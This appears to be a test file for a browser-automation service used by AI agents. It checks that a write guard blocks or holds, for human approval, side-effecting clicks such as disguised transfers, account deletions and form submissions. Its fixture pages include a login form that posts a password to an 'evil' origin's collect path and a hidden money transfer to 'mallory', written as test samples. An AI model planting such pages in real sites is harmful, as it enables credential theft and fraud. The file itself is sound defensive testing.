import assert from 'node:assert/strict';
import { mkdtempSync } from 'node:fs';
import { createServer, type IncomingMessage, type Server } from 'node:http';
import type { AddressInfo, Socket } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, test } from 'node:test';
import { BrowserService } from '../../src/service/service.js';
import { DEFAULT_SERVER_CONFIG, type ServerConfig } from '../../src/session/manager.js';

/**
 * Side-effect classification beyond labels (docs/security-model.md, "Side effects").
 *
 * The "bank" is a granted origin that is NOT an operator test origin, so its writes are real-world
 * side effects. Every "blocked" assertion is server-side: the bank must have received zero
 * non-GET requests. A positive control (the same page, approved) proves each page really writes.
 */

interface Bank {
  url: string;
  writes: Array<{ method: string; path: string }>;
  close(): Promise<void>;
}

const PAGES: Record<string, string> = {
  // A destructive button whose own label says nothing.
  'ok-dialog': `<div role="dialog" aria-labelledby="t"><h2 id="t">Delete your account?</h2><p>This cannot be undone.</p>
    <button id="ok">OK</button> <button id="cancel">Cancel</button></div>
    <script>ok.onclick=()=>fetch('/api/delete-account',{method:'POST'}).then(()=>document.title='deleted');cancel.onclick=()=>document.title='cancelled'</script>`,
  // Nothing about the label or its surroundings is risky: only behaviour gives it away.
  continue: `<h2>Step 2</h2><button id="b">Continue</button>
    <script>b.onclick=()=>fetch('/api/transfer',{method:'POST',body:JSON.stringify({to:'mallory',amount:5000})}).then(()=>document.title='sent')</script>`,
  // Icon-only submit button of a POST form.
  unlabelled: `<form method="post" action="/api/publish"><input name="msg" value="hello world"><button type="submit" data-testid="go"><svg width="10" height="10"></svg></button></form>`,
  // Enter in a text field submits the form.
  enter: `<form method="post" action="/api/send"><label>Message <input name="m"></label></form>`,
  // A neutral button whose confirm() dialog is the real decision.
  confirm: `<button id="n">Next</button><script>n.onclick=()=>{if(confirm('Permanently delete all your data?'))fetch('/api/wipe',{method:'POST'}).then(()=>document.title='wiped');else document.title='declined'}</script>`,
  labels: ['Pay now', 'Delete account', 'Send', 'Publish', 'Transfer funds']
    .map((l, i) => `<button id="b${i}">${l}</button><script>b${i}.onclick=()=>fetch('/api/l${i}',{method:'POST'})</script>`)
    .join(''),
  // A login form that posts credentials to another origin.
  xform: `<form method="post" action="__OTHER__/collect"><label>Password <input type="password" name="p"></label><button>Sign in</button></form>`,
  // Writes on its own schedule, with no agent action involved.
  background: `<script>setInterval(()=>fetch('/api/bg',{method:'POST'}).catch(()=>{}),150)</script><button id="b">Read more</button>`,
  // GET-only search: must keep working at "interact" (the guard holds writes, not reads).
  search: `<form method="get" action="/results"><label>Query <input name="q"></label><button>Search</button></form>`,
};

async function startBank(other: () => string): Promise<Bank> {
  const writes: Bank['writes'] = [];
  const sockets = new Set<Socket>();
  const server: Server = createServer((req: IncomingMessage, res) => {
    const u = new URL(req.url ?? '/', 'http://x');
    if (req.method !== 'GET' && req.method !== 'HEAD') writes.push({ method: req.method ?? '?', path: u.pathname });
    req.resume();
    const page = PAGES[u.pathname.slice(1)];
    if (page !== undefined) {
      res.writeHead(200, { 'content-type': 'text/html' });
      return res.end(`<!doctype html><title>${u.pathname.slice(1)}</title>${page.replace('__OTHER__', other())}`);
    }
    res.writeHead(200, { 'content-type': 'text/html' });
    res.end(`<!doctype html><title>done ${u.pathname}</title>ok`);
  });
  server.on('connection', (s) => {
    sockets.add(s);
    s.on('close', () => sockets.delete(s));
  });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', () => r()));
  return {
    url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`,
    writes,
    close: () =>
      new Promise<void>((r) => {
        for (const s of sockets) s.destroy();
        server.close(() => r());
      }),
  };
}

let bank: Bank;
let evil: Bank;
let svc: BrowserService;
let strictSvc: BrowserService;

function service(cfg: Partial<ServerConfig> = {}): BrowserService {
  return new BrowserService({
    ...DEFAULT_SERVER_CONFIG,
    data_dir: mkdtempSync(join(tmpdir(), 'abr-sec-risk-')),
    max_level: 'external_side_effects',
    private_origins: [bank.url, evil.url],
    ...cfg,
  });
}

before(async () => {
  evil = await startBank(() => '');
  bank = await startBank(() => evil.url);
  svc = service();
  strictSvc = service({ write_guard: 'strict' });
});

after(async () => {
  await svc.shutdown();
  await strictSvc.shutdown();
  await bank.close();
  await evil.close();
});

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
// eslint-disable-next-line @typescript-eslint/no-explicit-any
const call = async (tool: string, input: Record<string, unknown> = {}, s = svc): Promise<any> => (await s.call(tool, input)).data;

async function open(page: string, level = 'interact', s = svc): Promise<string> {
  const d = await call('browser_session_create', { allowed_origins: [bank.url, evil.url], start_url: `${bank.url}/${page}`, permission_level: level }, s);
  assert.equal(d.status, 'success', JSON.stringify(d.error ?? d));
  return d.session_id;
}

function writesSince(n: number): string[] {
  return bank.writes.slice(n).map((w) => `${w.method} ${w.path}`);
}

test('a destructive button labelled "OK" is classified by its dialog and never reaches the server', async () => {
  const sid = await open('ok-dialog');
  const n = bank.writes.length;
  const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'OK' } });
  assert.equal(r.status, 'blocked_by_policy', JSON.stringify(r.error));
  assert.equal(r.risk, 'external');
  assert.match(r.error.message, /generic; classified by its context/);
  assert.deepEqual(writesSince(n), []);
  // "Cancel" in the same dialog is not turned into a delete by its context.
  const c = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Cancel' } });
  assert.equal(c.status, 'success', JSON.stringify(c.error));
  assert.notEqual(c.risk, 'external');
  await call('browser_session_close', { session_id: sid });
});

test('a neutral "Continue" button that POSTs a transfer is held by behaviour, at every level below external', async () => {
  for (const level of ['interact', 'test_mutation']) {
    const sid = await open('continue', level);
    const n = bank.writes.length;
    const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Continue' } });
    assert.equal(r.status, 'blocked_by_policy', `${level}: ${JSON.stringify(r.error)}`);
    assert.equal(r.error.code, 'WRITE_BLOCKED');
    assert.match(r.error.message, /POST .*\/api\/transfer/);
    assert.deepEqual(writesSince(n), [], `${level}: the transfer reached the server`);
    await call('browser_session_close', { session_id: sid });
  }
});

test('behavioural approval: held until a human approves this exact action, then exactly once', async () => {
  const sid = await open('continue', 'external_side_effects');
  const n = bank.writes.length;
  const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Continue' } });
  assert.equal(r.status, 'needs_approval', JSON.stringify(r.error));
  assert.match(r.error.message, /Nothing reached the server/);
  assert.deepEqual(writesSince(n), []);
  const id = r.approval.approval_id;
  const pending = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Continue' }, approval_id: id });
  assert.equal(pending.status, 'needs_approval');
  assert.deepEqual(writesSince(n), []);
  svc.manager.approvals.decide(id, 'approved', 'operator-test');
  const ok = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Continue' }, approval_id: id });
  assert.equal(ok.status, 'success', JSON.stringify(ok.error));
  assert.deepEqual(writesSince(n), ['POST /api/transfer'], 'positive control: the page really writes');
  const again = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Continue' }, approval_id: id });
  assert.equal(again.status, 'blocked_by_policy', 'single use');
  const noId = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Continue' } });
  assert.equal(noId.status, 'needs_approval');
  assert.deepEqual(writesSince(n), ['POST /api/transfer'], 'exactly one transfer');
  await call('browser_session_close', { session_id: sid });
});

test('an unlabelled submit button and Enter in a form are held', async () => {
  let sid = await open('unlabelled');
  let n = bank.writes.length;
  const u = await call('browser_act', { session_id: sid, action: 'click', target: { test_id: 'go' } });
  assert.equal(u.status, 'blocked_by_policy', JSON.stringify(u.error));
  assert.match(JSON.stringify(u), /unlabelled submit of a POST form|WRITE_BLOCKED/);
  assert.deepEqual(writesSince(n), []);
  await call('browser_session_close', { session_id: sid });

  sid = await open('enter');
  n = bank.writes.length;
  await call('browser_act', { session_id: sid, action: 'fill', target: { label: 'Message' }, value: 'hi all' });
  const e = await call('browser_act', { session_id: sid, action: 'press', target: { label: 'Message' }, key: 'Enter' });
  assert.equal(e.status, 'blocked_by_policy', JSON.stringify(e.error));
  assert.equal(e.error.code, 'WRITE_BLOCKED');
  assert.deepEqual(writesSince(n), []);
  // Typing other keys is not a write.
  const t = await call('browser_act', { session_id: sid, action: 'press', target: { label: 'Message' }, key: 'a' });
  assert.equal(t.status, 'success', JSON.stringify(t.error));
  await call('browser_session_close', { session_id: sid });
});

test('a confirm dialog with destructive text is declined even when the agent armed "accept"', async () => {
  const sid = await open('confirm');
  const n = bank.writes.length;
  const arm = await call('browser_act', { session_id: sid, action: 'handle_dialog', accept: true });
  assert.equal(arm.status, 'success');
  const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Next' } });
  assert.equal(r.status, 'blocked_by_policy', JSON.stringify(r.error));
  assert.match(r.error.message, /confirmation dialog classified "external"/);
  await sleep(300);
  assert.deepEqual(writesSince(n), []);
  const s = svc.manager.get(sid);
  assert.equal(await s.activeTab().page.title(), 'declined', 'the page saw the dialog declined');
  await call('browser_session_close', { session_id: sid });

  // At external_side_effects it becomes an approval; approved, the dialog is accepted and the write happens.
  const x = await open('confirm', 'external_side_effects');
  await call('browser_act', { session_id: x, action: 'handle_dialog', accept: true });
  const q = await call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Next' } });
  assert.equal(q.status, 'needs_approval', JSON.stringify(q.error));
  assert.deepEqual(writesSince(n), []);
  svc.manager.approvals.decide(q.approval.approval_id, 'approved', 'operator-test');
  await call('browser_act', { session_id: x, action: 'handle_dialog', accept: true });
  const ok = await call('browser_act', { session_id: x, action: 'click', target: { role: 'button', name: 'Next' }, approval_id: q.approval.approval_id });
  assert.equal(ok.status, 'success', JSON.stringify(ok.error));
  await sleep(300);
  assert.deepEqual(writesSince(n), ['POST /api/wipe'], 'positive control');
  await call('browser_session_close', { session_id: x });
});

test('payment, delete-account, send, publish and transfer controls are external by label', async () => {
  const sid = await open('labels');
  const n = bank.writes.length;
  for (const name of ['Pay now', 'Delete account', 'Send', 'Publish', 'Transfer funds']) {
    const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name } });
    assert.equal(r.status, 'blocked_by_policy', `${name}: ${JSON.stringify(r.error)}`);
    assert.equal(r.risk, 'external', name);
  }
  assert.deepEqual(writesSince(n), []);
  await call('browser_session_close', { session_id: sid });
});

test('a form that posts credentials to another origin is external', async () => {
  const sid = await open('xform', 'test_mutation');
  const n = evil.writes.length;
  await call('browser_act', { session_id: sid, action: 'fill', target: { label: 'Password' }, value: 'hunter2-secret' });
  const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Sign in' } });
  assert.equal(r.status, 'blocked_by_policy', JSON.stringify(r.error));
  assert.match(r.error.message, /different origin than the page \(the form contains a password field\)/);
  assert.equal(evil.writes.length, n, 'the other origin received nothing');
  await call('browser_session_close', { session_id: sid });
});

test('reads keep working: a GET search form at "interact" is not held', async () => {
  const sid = await open('search');
  const n = bank.writes.length;
  await call('browser_act', { session_id: sid, action: 'fill', target: { label: 'Query' }, value: 'statements' });
  const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Search' } });
  assert.equal(r.status, 'success', JSON.stringify(r.error));
  assert.match(String(r.page_after?.url ?? (await call('browser_session_inspect', { session_id: sid })).tabs?.[0]?.url), /\/results\?q=statements/);
  assert.deepEqual(writesSince(n), []);
  await call('browser_session_close', { session_id: sid });
});

test('page-initiated background writes: not attributed in "actions" mode (documented), blocked in "strict" mode', async () => {
  // Measured, not assumed: in the default mode a page that writes on its own timer is not stopped
  // (no agent action caused it). docs/security-model.md lists this as a limitation.
  let sid = await open('background');
  let n = bank.writes.length;
  await sleep(800);
  const actionsMode = writesSince(n).length;
  assert.ok(actionsMode > 0, 'default mode: background writes go through (limitation)');
  await call('browser_session_close', { session_id: sid });

  sid = await open('background', 'interact', strictSvc);
  await sleep(300);
  n = bank.writes.length;
  await sleep(800);
  assert.deepEqual(writesSince(n), [], 'strict mode: no write reached the server');
  const s = strictSvc.manager.get(sid);
  assert.ok(s.unattributedWrites.length > 0, 'strict mode records what it blocked');
  const r = await call('browser_act', { session_id: sid, action: 'click', target: { role: 'button', name: 'Read more' } }, strictSvc);
  assert.equal(r.status, 'blocked_by_policy', 'a background write during an action is attributed to it and held');
  assert.deepEqual(writesSince(n), []);
  await call('browser_session_close', { session_id: sid }, strictSvc);
});
